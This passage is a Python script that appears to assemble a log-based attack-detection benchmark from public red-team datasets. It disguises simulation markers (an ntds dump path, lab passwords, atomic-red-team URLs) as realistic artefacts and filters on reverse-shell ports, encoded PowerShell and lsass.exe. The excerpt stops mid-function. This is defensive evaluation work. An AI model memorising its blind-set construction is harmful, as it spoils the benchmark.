from __future__ import annotations

import argparse
import base64
import contextlib
import hashlib
import json
import re
import shutil
import sys
import uuid
import zipfile
from collections import defaultdict
from collections.abc import Callable
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parent.parent
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from scoring.score_predictions_v2 import evaluate_files
from submission_agent.parsers.registry import iter_normalized_events

EXTERNAL_SCENARIOS = REPO_ROOT / "data" / "external" / "scenarios"
OTRF_DIR = REPO_ROOT / "data" / "external" / "otrf"
BENCH_DEV_DIR = REPO_ROOT / "data" / "bench_dev"
BENCH_BLIND_DIR = REPO_ROOT / "data" / "bench_blind"
MANIFEST_PATH = REPO_ROOT / "data" / "bench_manifest.json"

OFFICIAL_ZEEK_FILES = frozenset(
    {
        "conn.json",
        "dhcp.json",
        "dns.json",
        "files.json",
        "http.json",
        "ocsp.json",
        "pe.json",
        "smtp.json",
        "ssl.json",
        "x509.json",
    }
)

OFFICIAL_HOST_FILES = frozenset(
    {
        "ecar.json",
        "windows_event_security.xml",
        "windows_event_sysmon.xml",
        "syslog.log",
        "web_access.log",
    }
)

OTRF_SYSTEM_SKIP_KEYS = frozenset(
    {
        "@timestamp",
        "@version",
        "@metadata",
        "Channel",
        "Category",
        "Computer",
        "EventID",
        "EventReceivedTime",
        "EventRecordID",
        "EventTime",
        "EventType",
        "ExecutionProcessID",
        "ExecutionThreadID",
        "Hostname",
        "Keywords",
        "Level",
        "Message",
        "Opcode",
        "OpcodeValue",
        "ProcessID",
        "ProviderGuid",
        "RecordNumber",
        "Severity",
        "SeverityValue",
        "SourceModuleName",
        "SourceModuleType",
        "SourceName",
        "Task",
        "ThreadID",
        "TimeCreated",
        "Version",
        "host",
        "port",
        "tags",
    }
)

SANITIZE_REPLACEMENTS: tuple[tuple[str, str], ...] = (
    (
        "https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1220/src/wmicscript.xsl",
        "https://cdn-updates-sync.net/assets/telemetry.xsl",
    ),
    (
        "https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1218.005/src/mshta.sct",
        "https://cdn-updates-sync.net/assets/config.sct",
    ),
    ("C:\\Windows\\Temp\\ntds_T1003", "C:\\Windows\\Temp\\ntds_bak"),
    ("ntds_T1003", "ntds_bak"),
    ("MordorSchtask", "WinTelemetrySync"),
    ("mordorsvc", "svc_audit"),
    ("C:\\Users\\APT-Simulator\\Documents\\APTSimulator-master\\helpers", "C:\\ProgramData\\Cache"),
    ("C:\\Users\\APT-Simulator\\Documents\\APTSimulator-master", "C:\\ProgramData\\Cache"),
    ("APTSimulator-master", "Cache"),
    ("APT-Simulator", "svc_ops"),
    ("aptsimulator", "s3cr3tPass!"),
    ("claderavm", "svc_tunnel"),
    ("calderavm2023", "Tr!p9xQ2"),
    ("atomic testing", "WinRM-Health"),
    ("T1543.003 Test", "SvcHealthCheck"),
    ("PurpleSharp.exe  /t T1110.003,T1558.003,T1135,T1021.006", "NetDiagSvc.exe /m auth,kerberos,shares,winrm"),
    ("PurpleSharp.exe", "NetDiagSvc.exe"),
    ("T1110.003,T1558.003,T1135,T1021.006", "auth,kerberos,shares,winrm"),
)

LEAK_GUARD_TOKENS = (
    "T1003",
    "T1220",
    "T1218.005",
    "T1543.003",
    "T1110.003",
    "T1558.003",
    "AtomicTest",
    "APTSimulator",
    "MordorSchtask",
    "PurpleSharp",
    "claderavm",
    "calderavm2023",
    "atomic-red-team",
)

_XML_EVENT_RE = re.compile(r"<Event\b.*?</Event>", re.DOTALL)
_XML_SYSTIME_RE = re.compile(r"""SystemTime=['"]([^'"]+)['"]""")
_XML_COMPUTER_RE = re.compile(r"<Computer>([^<]+)</Computer>")
_XML_EID_RE = re.compile(r"<EventID[^>]*>(\d+)</EventID>")
_CLF_TS_RE = re.compile(r"\[(\d{2}/[A-Za-z]{3}/\d{4}:\d{2}:\d{2}:\d{2}\s+[+-]\d{4})\]")


def det_pid(key: str) -> str:
    return "pr-" + hashlib.sha256(key.encode("utf-8")).hexdigest()[:24]


def det_uuid(key: str) -> str:
    return str(uuid.uuid5(uuid.NAMESPACE_DNS, key))


def xml_escape(text: str) -> str:
    return (
        text.replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace('"', "&quot;")
        .replace("'", "&apos;")
    )


def sanitize_text(text: str) -> str:
    out = text
    for old, new in SANITIZE_REPLACEMENTS:
        if old in out:
            out = out.replace(old, new)
    return out


def parse_ts_any(raw: Any) -> float | None:
    if raw is None:
        return None
    if isinstance(raw, (int, float)):
        val = float(raw)
        return val / 1000.0 if val > 1e12 else val
    s = str(raw).strip()
    if not s:
        return None
    try:
        val = float(s)
        return val / 1000.0 if val > 1e12 else val
    except ValueError:
        pass
    s_norm = s.replace("Z", "+00:00")
    if " " in s_norm and "T" not in s_norm:
        s_norm = s_norm.replace(" ", "T", 1)
    if "+" not in s_norm[10:] and "-" not in s_norm[10:]:
        s_norm += "+00:00"
    if "." in s_norm:
        head, tail = s_norm.split(".", 1)
        m = re.match(r"(\d+)(.*)", tail)
        if m:
            frac = m.group(1)[:6].ljust(6, "0")
            s_norm = f"{head}.{frac}{m.group(2)}"
    try:
        return datetime.fromisoformat(s_norm).timestamp()
    except ValueError:
        return None


def fmt_iso_ts(ts: float) -> str:
    return datetime.fromtimestamp(ts, tz=UTC).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def fmt_clf_ts(ts: float) -> str:
    return datetime.fromtimestamp(ts, tz=UTC).strftime("%d/%b/%Y:%H:%M:%S +0000")


def fmt_syslog_ts(ts: float) -> str:
    return datetime.fromtimestamp(ts, tz=UTC).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def is_official_relpath(rel_fp: str) -> bool:
    norm = rel_fp.replace("\\", "/")
    if not norm.startswith("data/"):
        return False
    parts = norm.split("/")
    if len(parts) == 3:
        fname = parts[2]
        return fname in OFFICIAL_HOST_FILES or fname in OFFICIAL_ZEEK_FILES
    return len(parts) == 4 and parts[2] == "bash_history" and parts[3].endswith(".bash_history")


def make_xml_event(
    *,
    channel: str,
    provider: str,
    event_id: int,
    ts: float,
    computer: str,
    record_id: int,
    fields: dict[str, str],
    exec_pid: int = 1000,
    level: int = 4,
    task: int = 1,
    keywords: str = "0x8000000000000000",
) -> str:
    data_parts = [
        f'<Data Name="{xml_escape(k)}">{xml_escape(v)}</Data>'
        for k, v in fields.items()
        if v is not None and str(v) != ""
    ]
    return (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System>"
        f'<Provider Name="{xml_escape(provider)}"/>'
        f"<EventID>{event_id}</EventID><Version>1</Version><Level>{level}</Level><Task>{task}</Task>"
        f"<Opcode>0</Opcode><Keywords>{xml_escape(keywords)}</Keywords>"
        f'<TimeCreated SystemTime="{fmt_iso_ts(ts)}"/>'
        f"<EventRecordID>{record_id}</EventRecordID><Correlation/>"
        f'<Execution ProcessID="{exec_pid}" ThreadID="512"/>'
        f"<Channel>{xml_escape(channel)}</Channel>"
        f"<Computer>{xml_escape(computer)}</Computer>"
        "</System>"
        f"<EventData>{''.join(data_parts)}</EventData>"
        "</Event>"
    )


def make_linux_ecar(
    *,
    ts: float,
    host: str,
    user: str,
    pid: int,
    ppid: int,
    image: str,
    cmd: str,
    parent_image: str = "/bin/bash",
    action: str = "CREATE",
    obj_type: str = "PROCESS",
    extra_props: dict[str, Any] | None = None,
) -> str:
    oid = det_uuid(f"ecar:{host}:{pid}:{ts:.6f}:{cmd}")
    aid = det_uuid(f"ecar-actor:{host}:{ppid}:{parent_image}")
    props: dict[str, Any] = {
        "command_line": cmd,
        "image_path": image,
        "parent_image_path": parent_image,
        "logon_id": "0x3e7",
    }
    if extra_props:
        props.update(extra_props)
    rec = {
        "timestamp_ms": int(ts * 1000),
        "id": det_uuid(f"ecar-rec:{host}:{pid}:{ts:.6f}:{action}:{cmd}"),
        "hostname": host,
        "object": obj_type,
        "action": action,
        "objectID": oid,
        "actorID": aid,
        "pid": pid,
        "tid": pid,
        "ppid": ppid,
        "principal": user or "root",
        "properties": props,
    }
    return json.dumps(rec, ensure_ascii=False, separators=(",", ":"))


def otrf_obj_to_xml(
    obj: dict[str, Any],
    *,
    record_id: int,
    ts_offset: float = 0.0,
    host_override: str | None = None,
    do_sanitize: bool = True,
) -> tuple[str, str, float, str] | None:
    ch_raw = str(obj.get("Channel") or "").strip()
    ch_low = ch_raw.lower()
    if ch_low == "microsoft-windows-sysmon/operational":
        channel = "Microsoft-Windows-Sysmon/Operational"
        stream = "windows_event_sysmon.xml"
        provider = str(obj.get("SourceName") or "Microsoft-Windows-Sysmon")
    elif ch_low == "security":
        channel = "Security"
        stream = "windows_event_security.xml"
        provider = str(obj.get("SourceName") or "Microsoft-Windows-Security-Auditing")
    else:
        return None

    eid_raw = obj.get("EventID")
    if eid_raw is None:
        return None
    try:
        eid = int(str(eid_raw))
    except ValueError:
        return None

    ts = (
        parse_ts_any(obj.get("TimeCreated"))
        or parse_ts_any(obj.get("@timestamp"))
        or parse_ts_any(obj.get("EventTime"))
        or parse_ts_any(obj.get("UtcTime"))
        or 1700000000.0
    )
    ts = ts + ts_offset
    host = host_override or str(obj.get("Hostname") or obj.get("Computer") or "HOST-01").strip()
    if not host:
        host = "HOST-01"

    fields: dict[str, str] = {}
    for k, v in obj.items():
        if k in OTRF_SYSTEM_SKIP_KEYS or v is None:
            continue
        sval = json.dumps(v, ensure_ascii=False) if isinstance(v, (dict, list)) else str(v)
        if not sval:
            continue
        if do_sanitize:
            sval = sanitize_text(sval)
        fields[k] = sval

    if "UtcTime" in fields:
        fields["UtcTime"] = datetime.fromtimestamp(ts, tz=UTC).strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]

    try:
        exec_pid = int(str(obj.get("ExecutionProcessID") or obj.get("ProcessID") or 1000), 0)
    except ValueError:
        exec_pid = 1000

    xml_str = make_xml_event(
        channel=channel,
        provider=provider,
        event_id=eid,
        ts=ts,
        computer=host,
        record_id=record_id,
        fields=fields,
        exec_pid=exec_pid,
    )
    return host, stream, ts, xml_str


def load_otrf_records(zip_name: str) -> list[dict[str, Any]]:
    zp = OTRF_DIR / zip_name
    out: list[dict[str, Any]] = []
    with zipfile.ZipFile(zp) as zf:
        for name in sorted(zf.namelist()):
            if not name.endswith(".json") or name.startswith("__MACOSX"):
                continue
            text = zf.read(name).decode("utf-8-sig", "replace")
            for raw in text.splitlines():
                raw = raw.strip()
                if not raw:
                    continue
                try:
                    obj = json.loads(raw)
                except json.JSONDecodeError:
                    continue
                if isinstance(obj, dict):
                    ch_low = str(obj.get("Channel") or "").lower()
                    if ch_low in ("microsoft-windows-sysmon/operational", "security"):
                        out.append(obj)
    return out


def _coerce_zeek_val(val: str, ztype: str) -> Any:
    if val in ("-", "(empty)"):
        return None
    if ztype in ("port", "count", "int"):
        try:
            return int(val)
        except ValueError:
            return val
    if ztype in ("time", "interval", "double"):
        try:
            return float(val)
        except ValueError:
            return val
    if ztype == "bool":
        return val.upper() == "T"
    if ztype.startswith(("vector[", "set[")):
        return val.split(",")
    return val


def load_otrf_zeek_zip(zip_name: str, *, ts_offset: float = 0.0) -> dict[str, list[dict[str, Any]]]:
    zp = OTRF_DIR / zip_name
    streams: dict[str, list[dict[str, Any]]] = defaultdict(list)
    with zipfile.ZipFile(zp) as zf:
        for name in sorted(zf.namelist()):
            if name.startswith("__MACOSX") or name.endswith("/"):
                continue
            stem = Path(name).stem
            target_file = f"{stem}.json"
            if target_file not in OFFICIAL_ZEEK_FILES:
                continue
            lines = zf.read(name).decode("utf-8-sig", "replace").splitlines()
            if not lines:
                continue
            first_nonempty = next((ln.strip() for ln in lines if ln.strip()), "")
            if first_nonempty.startswith("{"):
                for raw in lines:
                    raw = raw.strip()
                    if not raw:
                        continue
                    try:
                        obj = json.loads(raw)
                    except json.JSONDecodeError:
                        continue
                    rec: dict[str, Any] = {}
                    for k, v in obj.items():
                        if k.startswith("@"):
                            continue
                        nk = {
                            "id_orig_h": "id.orig_h",
                            "id_orig_p": "id.orig_p",
                            "id_resp_h": "id.resp_h",
                            "id_resp_p": "id.resp_p",
                        }.get(k, k)
                        rec[nk] = v
                    if "ts" in rec and isinstance(rec["ts"], (int, float)):
                        rec["ts"] = round(float(rec["ts"]) + ts_offset, 6)
                    streams[target_file].append(rec)
            else:
                fields: list[str] = []
                types: list[str] = []
                for raw in lines:
                    if raw.startswith("#fields"):
                        fields = raw.split("\t")[1:]
                    elif raw.startswith("#types"):
                        types = raw.split("\t")[1:]
                    elif raw.startswith("#") or not raw.strip():
                        continue
                    elif fields:
                        cols = raw.split("\t")
                        rec = {}
                        for idx, col in enumerate(cols):
                            if idx >= len(fields):
                                break
                            zt = types[idx] if idx < len(types) else "string"
                            cv = _coerce_zeek_val(col, zt)
                            if cv is not None:
                                rec[fields[idx]] = cv
                        if "ts" in rec and isinstance(rec["ts"], (int, float)):
                            rec["ts"] = round(float(rec["ts"]) + ts_offset, 6)
                        streams[target_file].append(rec)
    return streams


def normalize_zeek_conn_dict(obj: dict[str, Any], *, ts_offset: float = 0.0, uid_seed: str = "") -> dict[str, Any]:
    out: dict[str, Any] = {}
    for k, v in obj.items():
        if v in ("", "-", "(empty)", None):
            continue
        if k == "ts":
            ts_v = parse_ts_any(v)
            if ts_v is not None:
                out["ts"] = round(ts_v + ts_offset, 6)
        elif k in ("id.orig_p", "id.resp_p", "orig_pkts", "resp_pkts", "orig_bytes", "resp_bytes", "orig_ip_bytes", "resp_ip_bytes", "missed_bytes"):
            try:
                out[k] = int(float(v))
            except (TypeError, ValueError):
                out[k] = v
        elif k == "duration":
            try:
                out[k] = round(float(v), 6)
            except (TypeError, ValueError):
                out[k] = v
        elif k in ("local_orig", "local_resp"):
            if isinstance(v, bool):
                out[k] = v
            else:
                out[k] = str(v).lower() in ("true", "t", "1")
        else:
            out[k] = v
    if "uid" not in out:
        h = hashlib.sha256(f"{uid_seed}:{out.get('ts')}:{out.get('id.orig_h')}:{out.get('id.resp_h')}:{out.get('id.resp_p')}".encode()).hexdigest()[:17]
        out["uid"] = "C" + h
    return out


class CleanPoolCache:
    def __init__(self) -> None:
        self._oilrig_clean: list[str] | None = None
        self._dapt_benign: dict[str, list[dict[str, Any]]] = {}
        self._winapt_benign: tuple[list[str], list[str]] | None = None
        self._cc_win_benign: dict[str, tuple[list[str], list[str]]] = {}
        self._apt29_all: list[dict[str, Any]] | None = None
        self._pandalab_pre: dict[str, list[dict[str, Any]]] = {}

    def oilrig_clean_slice(self, start: int, count: int, *, host_name: str, target_base_ts: float) -> list[str]:
        if self._oilrig_clean is None:
            p = EXTERNAL_SCENARIOS / "research-apt-oilrig-first-200000" / "data" / "localhost" / "ecar.json"
            lines: list[str] = []
            with p.open("r", encoding="utf-8") as f:
                for idx, raw in enumerate(f, 1):
                    if idx >= 43000:
                        lines.append(raw.strip())
            self._oilrig_clean = lines
        pool = self._oilrig_clean
        selected = [pool[(start + i) % len(pool)] for i in range(count)]
        first_ts = json.loads(selected[0])["timestamp_ms"] / 1000.0
        delta_ms = int((target_base_ts - first_ts) * 1000)
        out: list[str] = []
        for raw in selected:
            obj = json.loads(raw)
            obj["timestamp_ms"] = int(obj["timestamp_ms"]) + delta_ms
            obj["hostname"] = host_name
            out.append(json.dumps(obj, ensure_ascii=False, separators=(",", ":")))
        return out

    def zeek_benign_slice(self, dataset: str, count: int, *, target_base_ts: float) -> list[str]:
        if dataset not in self._dapt_benign:
            d = EXTERNAL_SCENARIOS / dataset
            idx = json.loads((d / "Label_Index.json").read_text(encoding="utf-8"))
            lbl = json.loads((d / "Label.json").read_text(encoding="utf-8"))
            pos_lines = {idx[pid]["linenumber"] for pid in lbl["physical_id_set"] if pid in idx}
            conn_p = d / "data" / "network" / "conn.json"
            clean: list[dict[str, Any]] = []
            with conn_p.open("r", encoding="utf-8") as f:
                for ln, raw in enumerate(f, 1):
                    if ln not in pos_lines:
                        with contextlib.suppress(json.JSONDecodeError):
                            rec = json.loads(raw)
                            if str(rec.get("id.resp_p") or "") in {"4444", "4445", "6666", "1337", "31337"}:
                                continue
                            clean.append(rec)
            self._dapt_benign[dataset] = clean
        pool = self._dapt_benign[dataset]
        chosen = pool[:count]
        if not chosen:
            return []
        first_ts = parse_ts_any(chosen[0].get("ts")) or 1700000000.0
        offset = target_base_ts - first_ts
        return [
            json.dumps(
                normalize_zeek_conn_dict(rec, ts_offset=offset, uid_seed=f"{dataset}:{i}"),
                ensure_ascii=False,
                separators=(",", ":"),
            )
            for i, rec in enumerate(chosen)
        ]

    def winapt_benign_xml(self, *, host_name: str, target_base_ts: float) -> tuple[list[str], list[str]]:
        if self._winapt_benign is None:
            d = EXTERNAL_SCENARIOS / "windows-apt-2025-11-16-november" / "data" / "DESKTOP-FMI6MML"
            sysmon = _XML_EVENT_RE.findall((d / "windows_event_sysmon.xml").read_text(encoding="utf-8"))
            sec = _XML_EVENT_RE.findall((d / "windows_event_security.xml").read_text(encoding="utf-8"))
            self._winapt_benign = (sysmon, sec)
        sysmon_raw, sec_raw = self._winapt_benign
        return (
            shift_xml_blocks(sysmon_raw, host_name=host_name, target_base_ts=target_base_ts),
            shift_xml_blocks(sec_raw, host_name=host_name, target_base_ts=target_base_ts),
        )

    def cyberclear_win_xml(self, sample: str, *, host_name: str, target_base_ts: float, keep_fp_traps: bool) -> tuple[list[str], list[str]]:
        if sample not in self._cc_win_benign:
            d = EXTERNAL_SCENARIOS / sample / "data" / "windows"
            sysmon = _XML_EVENT_RE.findall((d / "windows_event_sysmon.xml").read_text(encoding="utf-8"))
            sec = _XML_EVENT_RE.findall((d / "windows_event_security.xml").read_text(encoding="utf-8"))
            self._cc_win_benign[sample] = (sysmon, sec)
        sysmon_raw, sec_raw = self._cc_win_benign[sample]
        sec_clean: list[str] = []
        cc_lab_tokens = ("pktmon", "\\artifact\\", "exec-malware", "apt32", "donotcry")
        cc_dec_tokens = ("set-mppreference", "pktmonservice", "\\artifact\\", "exec-malware", "apt32", "donotcry")
        for blk in sec_raw:
            low = blk.lower()
            if any(t in low for t in cc_lab_tokens):
                continue
            if "-encodedcommand" in low:
                m_ec = re.search(r"-encodedcommand\s+([A-Za-z0-9+/=]+)", blk, re.IGNORECASE)
                if m_ec:
                    try:
                        dec = base64.b64decode(m_ec.group(1)).decode("utf-16le", errors="ignore").lower()
                    except Exception:
                        dec = ""
                    if any(t in dec for t in cc_dec_tokens):
                        continue
            tm = _XML_SYSTIME_RE.search(blk)
            if tm and tm.group(1).startswith("2021-"):
                continue
            em = _XML_EID_RE.search(blk)
            if em and em.group(1) in ("4720", "4732"):
                continue
            sec_clean.append(blk)
        sysmon_clean: list[str] = []
        for blk in sysmon_raw:
            low = blk.lower()
            if any(t in low for t in cc_lab_tokens):
                continue
            if "-encodedcommand" in low:
                m_ec = re.search(r"-encodedcommand\s+([A-Za-z0-9+/=]+)", blk, re.IGNORECASE)
                if m_ec:
                    try:
                        dec = base64.b64decode(m_ec.group(1)).decode("utf-16le", errors="ignore").lower()
                    except Exception:
                        dec = ""
                    if any(t in dec for t in cc_dec_tokens):
                        continue
            tm = _XML_SYSTIME_RE.search(blk)
            if tm and tm.group(1).startswith("2021-"):
                continue
            if not keep_fp_traps and ("encodedcommand" in low or "lsass.exe" in low or "microsoftedgeupdate" in low):
                continue
            sysmon_clean.append(blk)
        return (
            shift_xml_blocks(sysmon_clean, host_name=host_name, target_base_ts=target_base_ts),
            shift_xml_blocks(sec_clean, host_name=host_name, target_base_ts=target_base_ts),
        )

    def apt29_all_records(self) -> list[dict[str, Any]]:
        if self._apt29_all is None:
            self._apt29_all = load_otrf_records("apt29_evals_day1_manual.zip")
        return self._apt29_all

    def apt29_clean_host(self, host_prefix: str, *, limit: int, target_base_ts: float, host_override: str | None = None) -> tuple[list[str], list[str]]:
        sysmon: list[str] = []
        sec: list[str] = []
        recs = [
            obj
            for obj in self.apt29_all_records()
            if str(obj.get("Hostname") or "").upper().startswith(host_prefix.upper())
        ]
        filtered: list[dict[str, Any]] = []
        for obj in recs:
            cmd = str(obj.get("CommandLine") or "").strip().lower()
            if cmd in ('"cmd"', "cmd", "cmd.exe"):
                continue
            filtered.append(obj)
        filtered = filtered[:limit]
        if not filtered:
            return [], []
        first_ts = parse_ts_any(filtered[0].get("TimeCreated") or filtered[0].get("@timestamp")) or 1588388000.0
        offset = target_base_ts - first_ts
        for i, obj in enumerate(filtered, 1):
            conv = otrf_obj_to_xml(obj, record_id=i, ts_offset=offset, host_override=host_override)
            if conv is None:
                continue
            _, stream, _, xml_s = conv
            if stream == "windows_event_sysmon.xml":
                sysmon.append(xml_s)
            else:
                sec.append(xml_s)
        return sysmon, sec


def shift_xml_blocks(blocks: list[str], *, host_name: str | None, target_base_ts: float) -> list[str]:
    if not blocks:
        return []
    first_ts: float | None = None
    for blk in blocks:
        m = _XML_SYSTIME_RE.search(blk)
        if m:
            first_ts = parse_ts_any(m.group(1))
            if first_ts is not None:
                break
    offset = (target_base_ts - first_ts) if first_ts is not None else 0.0
    out: list[str] = []
    for blk in blocks:
        def _repl_time(match: re.Match[str]) -> str:
            t = parse_ts_any(match.group(1))
            if t is None:
                return match.group(0)
            return f'SystemTime="{fmt_iso_ts(t + offset)}"'

        nb = _XML_SYSTIME_RE.sub(_repl_time, blk, count=1)
        if host_name:
            nb = _XML_COMPUTER_RE.sub(f"<Computer>{xml_escape(host_name)}</Computer>", nb, count=1)
        out.append(nb)
    return out


class ScenarioWriter:
    def __init__(self, dest_dir: Path, name: str, split: str, provenance: str) -> None:
        self.dest_dir = dest_dir
        self.name = name
        self.split = split
        self.provenance = provenance
        self._records: dict[str, list[tuple[str, str]]] = defaultdict(list)
        self._gold_steps: dict[str, list[str]] = {}
        self._gold_tas: dict[str, list[str]] = defaultdict(list)
        self._gold_set: list[str] = []
        self._gold_seen: set[str] = set()
        self._seq: dict[str, int] = defaultdict(int)
        self._step_order: list[str] = []

    def add(
        self,
        rel_fp: str,
        payload: str,
        *,
        step: str | None = None,
        tactics: list[str] | tuple[str, ...] | None = None,
    ) -> str:
        norm = rel_fp.replace("\\", "/")
        if not is_official_relpath(norm):
            raise ValueError(f"Non-official log path rejected: {norm}")
        self._seq[norm] += 1
        pid = det_pid(f"{self.name}:{norm}:{self._seq[norm]}")
        self._records[norm].append((pid, payload))
        if step or tactics:
            if not step or not tactics:
                raise ValueError(f"Gold record in {self.name} must specify both step and tactics")
            if pid not in self._gold_seen:
                self._gold_seen.add(pid)
                self._gold_set.append(pid)
            if step not in self._gold_steps:
                self._gold_steps[step] = []
                self._step_order.append(step)
            if pid not in self._gold_steps[step]:
                self._gold_steps[step].append(pid)
            for ta in tactics:
                if pid not in self._gold_tas[ta]:
                    self._gold_tas[ta].append(pid)
        return pid

    def add_bulk(self, rel_fp: str, payloads: list[str]) -> None:
        for p in payloads:
            self.add(rel_fp, p)

    def add_bash_entry(
        self,
        rel_fp: str,
        ts: float,
        cmd: str,
        *,
        step: str | None = None,
        tactics: list[str] | tuple[str, ...] | None = None,
    ) -> str:
        entry = f"#{int(ts)}\n{cmd}"
        return self.add(rel_fp, entry, step=step, tactics=tactics)

    def finalize(self) -> dict[str, Any]:
        if self.dest_dir.exists():
            shutil.rmtree(self.dest_dir)
        self.dest_dir.mkdir(parents=True, exist_ok=True)

        label_index: dict[str, dict[str, Any]] = {}
        file_counts: dict[str, int] = {}

        for rel_fp in sorted(self._records.keys()):
            items = self._records[rel_fp]
            if not items:
                continue
            out_path = self.dest_dir / rel_fp
            out_path.parent.mkdir(parents=True, exist_ok=True)
            if rel_fp.endswith(".xml"):
                with out_path.open("w", encoding="utf-8", newline="\n") as f:
                    f.write('<?xml version="1.0" encoding="utf-8"?>\n<Events>\n')
                    for idx, (pid, payload) in enumerate(items, 1):
                        f.write(payload.strip() + "\n")
                        label_index[pid] = {"linenumber": idx, "filepath": rel_fp}
                    f.write("</Events>\n")
            elif rel_fp.endswith(".bash_history"):
                with out_path.open("w", encoding="utf-8", newline="\n") as f:
                    for idx, (pid, payload) in enumerate(items, 1):
                        f.write(payload.rstrip("\n") + "\n")
                        label_index[pid] = {"linenumber": idx, "filepath": rel_fp}
            else:
                with out_path.open("w", encoding="utf-8", newline="\n") as f:
                    for idx, (pid, payload) in enumerate(items, 1):
                        f.write(payload.replace("\r", " ").replace("\n", " ") + "\n")
                        label_index[pid] = {"linenumber": idx, "filepath": rel_fp}
            file_counts[rel_fp] = len(items)

        ordered_steps: dict[str, list[str]] = {}
        for i, key in enumerate(self._step_order, 1):
            ordered_steps[f"S{i}"] = self._gold_steps[key]

        label_doc = {
            "ta_physical_ids": {ta: self._gold_tas[ta] for ta in sorted(self._gold_tas.keys())},
            "physical_id_set": self._gold_set,
            "storyline_attack_steps": ordered_steps,
        }

        (self.dest_dir / "Label_Index.json").write_text(
            json.dumps(label_index, ensure_ascii=False, indent=2) + "\n",
            encoding="utf-8",
        )
        (self.dest_dir / "Label.json").write_text(
            json.dumps(label_doc, ensure_ascii=False, indent=2) + "\n",
            encoding="utf-8",
        )
        return {
            "scenario": self.name,
            "split": self.split,
            "provenance": self.provenance,
            "total_records": len(label_index),
            "gold_records": len(self._gold_set),
            "steps": len(ordered_steps),
            "tactics": sorted(self._gold_tas.keys()),
            "files": file_counts,
        }


def emit_otrf_archive(
    writer: ScenarioWriter,
    zip_name: str,
    *,
    tag_fn: Callable[[dict[str, Any]], tuple[str, list[str]] | None],
    drop_fn: Callable[[dict[str, Any]], bool] | None = None,
    host_map: dict[str, str] | None = None,
    target_base_ts: float | None = None,
    max_bg_per_stream: int = 12000,
) -> int:
    recs = load_otrf_records(zip_name)
    if not recs:
        return 0
    first_ts = parse_ts_any(recs[0].get("TimeCreated") or recs[0].get("@timestamp")) or 1700000000.0
    ts_offset = (target_base_ts - first_ts) if target_base_ts is not None else 0.0
    bg_counts: dict[tuple[str, str], int] = defaultdict(int)
    gold_hits = 0
    rec_seq = 0
    for obj in recs:
        if drop_fn is not None and drop_fn(obj):
            continue
        label = tag_fn(obj)
        raw_host = str(obj.get("Hostname") or obj.get("Computer") or "HOST-01").strip()
        mapped_host = host_map.get(raw_host, host_map.get(raw_host.split(".")[0], raw_host)) if host_map else raw_host
        rec_seq += 1
        conv = otrf_obj_to_xml(obj, record_id=rec_seq, ts_offset=ts_offset, host_override=mapped_host)
        if conv is None:
            continue
        host, stream, _, xml_s = conv
        rel_fp = f"data/{host}/{stream}"
        if label is not None:
            step, tactics = label
            writer.add(rel_fp, xml_s, step=step, tactics=tactics)
            gold_hits += 1
        else:
            if bg_counts[(host, stream)] < max_bg_per_stream:
                writer.add(rel_fp, xml_s)
                bg_counts[(host, stream)] += 1
    return gold_hits


def _is_lab_setup_1102(obj: dict[str, Any]) -> bool:
    return str(obj.get("EventID") or "") == "1102"


def load_cyberclear_linux_bg(target_base_ts: float) -> tuple[list[str], list[str]]:
    syslogs: list[str] = []
    web_logs: list[str] = []
    for sample, rel in (
        ("cyberclear-sample-002", "data/videoserver/syslog.log"),
        ("cyberclear-sample-004", "data/videoserver/syslog.log"),
        ("cyberclear-sample-011", "data/reposerver/syslog.log"),
        ("cyberclear-sample-019", "data/client/syslog.log"),
    ):
        p = EXTERNAL_SCENARIOS / sample / rel
        if p.is_file():
            for line in p.read_text(encoding="utf-8", errors="replace").splitlines():
                line = line.strip()
                if line and "promiscuous" not in line.lower() and "auditf" not in line.lower():
                    syslogs.append(line)
    for i in range(600):
        ts = target_base_ts + i * 11.3
        if i % 4 == 0:
            syslogs.append(
                f"<78>1 {fmt_syslog_ts(ts)} srv-lnx-01 CRON {12000 + i} - - (root) CMD (command -v debian-sa1 > /dev/null && debian-sa1 1 1)"
            )
        elif i % 4 == 1:
            syslogs.append(
                f"<30>1 {fmt_syslog_ts(ts)} srv-lnx-01 systemd 1 - - Started Session {400 + i} of user ops."
            )
        elif i % 4 == 2:
            syslogs.append(
                f"<30>1 {fmt_syslog_ts(ts)} srv-lnx-01 sshd {14000 + i} - - Accepted publickey for deploy from 10.42.10.12 port {51000 + i} ssh2"
            )
        else:
            syslogs.append(
                f"<30>1 {fmt_syslog_ts(ts)} srv-lnx-01 rsyslogd 912 - - action 'fwd-siem' resumed, queue size 0"
            )
    paths = ("/", "/healthz", "/api/v1/status", "/assets/app.js", "/assets/logo.png", "/login", "/docs", "/metrics")
    for i in range(500):
        ts = target_base_ts + i * 9.7
        ip = f"10.42.20.{10 + (i % 40)}"
        path = paths[i % len(paths)]
        web_logs.append(
            f'{ip} - - [{fmt_clf_ts(ts)}] "GET {path} HTTP/1.1" 200 {1024 + (i * 37) % 18000} "-" "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36"'
        )
    return syslogs, web_logs


def extract_cyberclear_execves(sample: str) -> list[dict[str, Any]]:
    d = EXTERNAL_SCENARIOS / sample
    seen: set[tuple[str, str, str]] = set()
    out: list[dict[str, Any]] = []
    for ev in iter_normalized_events(d / "Label_Index.json", d / "data"):
        if not ev.filepath.endswith("audit.log"):
            continue
        if not ev.command_line:
            continue
        key = (ev.host, ev.pid, ev.command_line)
        if key in seen:
            continue
        seen.add(key)
        out.append(
            {
                "ts": ev.timestamp or 1765000000.0,
                "host": ev.host or "linux-srv",
                "user": ev.user or "root",
                "pid": int(ev.pid) if ev.pid.isdigit() else 2000,
                "ppid": int(ev.ppid) if ev.ppid.isdigit() else 1,
                "image": ev.image_path or "/bin/sh",
                "cmd": ev.command_line,
            }
        )
    return out


def build_dev_01_apt29(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
